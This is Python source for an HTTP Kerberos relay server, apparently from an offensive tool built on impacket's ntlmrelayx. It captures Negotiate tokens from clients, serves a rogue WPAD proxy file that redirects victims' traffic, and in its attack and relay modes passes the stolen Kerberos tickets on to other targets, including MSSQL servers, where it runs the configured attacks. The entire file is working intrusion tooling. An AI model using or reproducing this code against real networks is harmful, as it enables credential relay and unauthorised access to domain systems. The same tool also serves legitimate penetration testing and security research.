try:
    import SimpleHTTPServer
    import SocketServer
except ImportError:
    import http.server as SimpleHTTPServer
    import socketserver as SocketServer
import socket
import base64
import random
import string
from six import PY2, b

from impacket import ntlm, LOG
from impacket.smbserver import outputToJohnFormat, writeJohnOutputToFile
from impacket.examples.ntlmrelayx.utils.targetsutils import TargetsProcessor
from impacket.examples.ntlmrelayx.servers import HTTPRelayServer
from lib.utils.kerberos import get_kerberos_loot, get_auth_data

class HTTPKrbRelayServer(HTTPRelayServer):
    """
    HTTP Kerberos relay server. Mostly extended from ntlmrelayx.
    Only required functions are overloaded
    """

    class HTTPHandler(HTTPRelayServer.HTTPHandler):
        def __init__(self,request, client_address, server):
            self.server = server
            self.protocol_version = 'HTTP/1.1'
            self.challengeMessage = None
            self.client = None
            self.machineAccount = None
            self.machineHashes = None
            self.domainIp = None
            self.authUser = None
            self.wpad = 'function FindProxyForURL(url, host){if ((host == "localhost") || shExpMatch(host, "localhost.*") ||(host == "127.0.0.1")) return "DIRECT"; if (dnsDomainIs(host, "%s")) return "DIRECT"; return "PROXY %s:80; DIRECT";} '
            LOG.info("HTTPD: Received connection from %s, prompting for authentication", client_address[0])
            try:
                SimpleHTTPServer.SimpleHTTPRequestHandler.__init__(self,request, client_address, server)
            except Exception as e:
                LOG.error(str(e))
                LOG.debug(traceback.format_exc())

        def getheader(self, header):
            try:
                return self.headers.getheader(header)
            except AttributeError:
                return self.headers.get(header)

        def do_PROPFIND(self):
            proxy = False
            if (".jpg" in self.path) or (".JPG" in self.path):
                content = b"""<?xml version="1.0"?><D:multistatus xmlns:D="DAV:"><D:response><D:href>http://webdavrelay/file/image.JPG/</D:href><D:propstat><D:prop><D:creationdate>2016-11-12T22:00:22Z</D:creationdate><D:displayname>image.JPG</D:displayname><D:getcontentlength>4456</D:getcontentlength><D:getcontenttype>image/jpeg</D:getcontenttype><D:getetag>4ebabfcee4364434dacb043986abfffe</D:getetag><D:getlastmodified>Mon, 20 Mar 2017 00:00:22 GMT</D:getlastmodified><D:resourcetype></D:resourcetype><D:supportedlock></D:supportedlock><D:ishidden>0</D:ishidden></D:prop><D:status>HTTP/1.1 200 OK</D:status></D:propstat></D:response></D:multistatus>"""
            else:
                content = b"""<?xml version="1.0"?><D:multistatus xmlns:D="DAV:"><D:response><D:href>http://webdavrelay/file/</D:href><D:propstat><D:prop><D:creationdate>2016-11-12T22:00:22Z</D:creationdate><D:displayname>a</D:displayname><D:getcontentlength></D:getcontentlength><D:getcontenttype></D:getcontenttype><D:getetag></D:getetag><D:getlastmodified>Mon, 20 Mar 2017 00:00:22 GMT</D:getlastmodified><D:resourcetype><D:collection></D:collection></D:resourcetype><D:supportedlock></D:supportedlock><D:ishidden>0</D:ishidden></D:prop><D:status>HTTP/1.1 200 OK</D:status></D:propstat></D:response></D:multistatus>"""

            messageType = 0
            if PY2:
                autorizationHeader = self.headers.getheader('Authorization')
            else:
                autorizationHeader = self.headers.get('Authorization')
            if autorizationHeader is None:
                self.do_AUTHHEAD(message=b'Negotiate')
                return
            else:
                auth_header = autorizationHeader
                try:
                    _, blob = auth_header.split('Negotiate')
                    token = base64.b64decode(blob.strip())
                except:
                    self.do_AUTHHEAD(message=b'Negotiate', proxy=proxy)
                    return

            if b'NTLMSSP' in token:
                LOG.info('HTTPD: Client %s is using NTLM authentication instead of Kerberos' % self.client_address[0])
                return

            if self.server.config.mode == 'ATTACK':
                # Are we in attack mode? If so, launch attack against all targets
                # If you're looking for the magic, it's in lib/utils/kerberos.py
                authdata = get_kerberos_loot(token, self.server.config)
                # If we are here, it was succesful
                self.do_attack(authdata)

            if self.server.config.mode == 'RELAY':
                # If you're looking for the magic, it's in lib/utils/kerberos.py
                authdata = get_auth_data(token, self.server.config)
                self.do_relay(authdata)


            self.send_response(207, "Multi-Status")
            self.send_header('Content-Type', 'application/xml')
            self.send_header('Content-Length', str(len(content)))
            self.end_headers()
            self.wfile.write(content)

        def do_GET(self):
            messageType = 0
            if self.server.config.mode == 'REDIRECT':
                self.do_SMBREDIRECT()
                return

            LOG.info('HTTPD: Client requested path: %s' % self.path.lower())

            # Serve WPAD if:
            # - The client requests it
            # - A WPAD host was provided in the command line options
            # - The client has not exceeded the wpad_auth_num threshold yet
            if self.path.lower() == '/wpad.dat' and self.server.config.serve_wpad and self.should_serve_wpad(self.client_address[0]):
                LOG.info('HTTPD: Serving PAC file to client %s' % self.client_address[0])
                self.serve_wpad()
                return

            # Determine if the user is connecting to our server directly or attempts to use it as a proxy
            if self.command == 'CONNECT' or (len(self.path) > 4 and self.path[:4].lower() == 'http'):
                proxy = True
            else:
                proxy = False

            # TODO: Handle authentication that isn't complete the first time

            if (proxy and self.getheader('Proxy-Authorization') is None) or (not proxy and self.getheader('Authorization') is None):
                self.do_AUTHHEAD(message=b'Negotiate', proxy=proxy)
                return
            else:
                if proxy:
                    auth_header = self.getheader('Proxy-Authorization')
                else:
                    auth_header = self.getheader('Authorization')

                try:
                    _, blob = auth_header.split('Negotiate')
                    token = base64.b64decode(blob.strip())
                except:
                    self.do_AUTHHEAD(message=b'Negotiate', proxy=proxy)
                    return
            if b'NTLMSSP' in token:
                LOG.info('HTTPD: Client %s is using NTLM authentication instead of Kerberos' % self.client_address[0])
                return
            
            if self.server.config.mode == 'ATTACK':
                # Are we in attack mode? If so, launch attack against all targets
                # If you're looking for the magic, it's in lib/utils/kerberos.py
                authdata = get_kerberos_loot(token, self.server.config)
                # If we are here, it was succesful
                self.do_attack(authdata)

            if self.server.config.mode == 'RELAY':
                # Bidirectional: second request carries final token + relay id
                relay_id = self.headers.get('X-Mssql-Relay-Id')
                if relay_id:
                    # Skip AP-REQ parsing; do_relay handles the second leg
                    self.do_relay(None)
                    return
                # First request: parse AP-REQ
                authdata = get_auth_data(token, self.server.config)
                self.do_relay(authdata)
                return

            # And answer 404 not found
            self.send_response(404)
            self.send_header('WWW-Authenticate', 'Negotiate')
            self.send_header('Content-type', 'text/html')
            self.send_header('Content-Length','0')
            self.send_header('Connection','close')
            self.end_headers()
            return

        def do_attack(self, authdata):
            self.authUser = '%s/%s' % (authdata['domain'], authdata['username'])
            # No SOCKS, since socks is pointless when you can just export the tickets
            # instead we iterate over all the targets
            for target in self.server.config.target.originalTargets:
                parsed_target = target
                if parsed_target.scheme.upper() in self.server.config.attacks:
                    client = self.server.config.protocolClients[target.scheme.upper()](self.server.config, parsed_target)
                    client.initConnection(authdata, self.server.config.dcip)
                    # We have an attack.. go for it
                    attack = self.server.config.attacks[parsed_target.scheme.upper()]
                    client_thread = attack(self.server.config, client.session, self.authUser)
                    client_thread.start()
                else:
                    LOG.error('No attack configured for %s', parsed_target.scheme.upper())

        def do_relay(self, authdata):
            import uuid
            import threading

            relay_id = self.headers.get('X-Mssql-Relay-Id')
            # Second request: final token from DCOM client
            if relay_id:
                session = self.server.config.mssql_relay_sessions.get(relay_id)
                if not session:
                    LOG.error('Unknown relay id %s', relay_id)
                    self.send_response(404)
                    self.end_headers()
                    return
                # Decode final token
                auth_header = self.headers.get('Authorization')
                final_token = None
                if auth_header:
                    try:
                        _, blob = auth_header.split('Negotiate')
                        final_token = base64.b64decode(blob.strip())
                    except Exception:
                        pass
                if not final_token:
                    LOG.error('No final token in second request')
                    self.send_response(400)
                    self.end_headers()
                    return

                session['final_token'] = final_token
                session['final_token_event'].set()
                # Wait for completion
                session['done_event'].wait(timeout=30)
                result = session.get('result', 'FAIL')
                # Cleanup
                self.server.config.mssql_relay_sessions.pop(relay_id, None)

                self.send_response(200)
                self.send_header('Content-Type', 'text/plain')
                body = result.encode()
                self.send_header('Content-Length', str(len(body)))
                self.end_headers()
                self.wfile.write(body)
                return

            # First request: AP-REQ from DCOM client
            self.authUser = '%s/%s' % (authdata['domain'], authdata['username'])
            sclass, host = authdata['service'].split('/', 1)
            host = host.split(':', 1)[0]

            for target in self.server.config.target.originalTargets:
                parsed_target = target
                if host.lower() in parsed_target.hostname.lower():
                    relay_id = str(uuid.uuid4())
                    session = {
                        'relay_id': relay_id,
                        'aprep': None,
                        'aprep_event': threading.Event(),
                        'final_token': None,
                        'final_token_event': threading.Event(),
                        'result': None,
                        'done_event': threading.Event(),
                        'client': None,
                    }
                    self.server.config.mssql_relay_sessions[relay_id] = session

                    client = self.server.config.protocolClients[target.scheme.upper()](self.server.config, parsed_target)

                    def worker():
                        import traceback
                        try:
                            ok = client.initConnectionBidir(authdata, session, self.server.config.dcip)
                            if not ok:
                                session['result'] = 'FAIL'
                            else:
                                # Run the configured MSSQL attack (queries) on
                                # the authenticated session, just like the
                                # one-shot relay path does.
                                if hasattr(client, 'setClientId'):
                                    client.setClientId()
                                attack_cls = self.server.config.attacks[parsed_target.scheme.upper()]
                                attack = attack_cls(
                                    self.server.config,
                                    client.session,
                                    self.authUser,
                                    target=parsed_target,
                                    relay_client=client,
                                )
                                attack.run()
                                session['result'] = 'OK'
                        except Exception as e:
                            LOG.error('Bidir relay exception: %s', e)
                            LOG.error(traceback.format_exc())
                            session['result'] = 'FAIL: %s' % e
                        finally:
                            session['done_event'].set()

                    t = threading.Thread(target=worker, daemon=True)
                    t.start()

                    # Wait for AP-REP
                    session['aprep_event'].wait(timeout=30)
                    aprep = session.get('aprep')
                    if not aprep:
                        LOG.error('No AP-REP received from SQL')
                        self.server.config.mssql_relay_sessions.pop(relay_id, None)
                        self.send_response(500)
                        self.end_headers()
                        return

                    # Return AP-REP to DCOM client
                    LOG.info('Returning raw Kerberos AP-REP (%d bytes, head=%s)',
                             len(aprep), aprep[:16].hex())
                    import base64 as _b64
                    encoded = _b64.b64encode(aprep).decode()
                    self.send_response(200)
                    self.send_header('WWW-Authenticate', 'Negotiate ' + encoded)
                    self.send_header('X-Mssql-Relay-Id', relay_id)
                    self.send_header('Content-Type', 'text/html')
                    self.send_header('Content-Length', '0')
                    self.end_headers()
                    return
            # Still here? Then no target was found matching this SPN
            LOG.error('No target configured that matches the hostname of the SPN in the ticket: %s', host)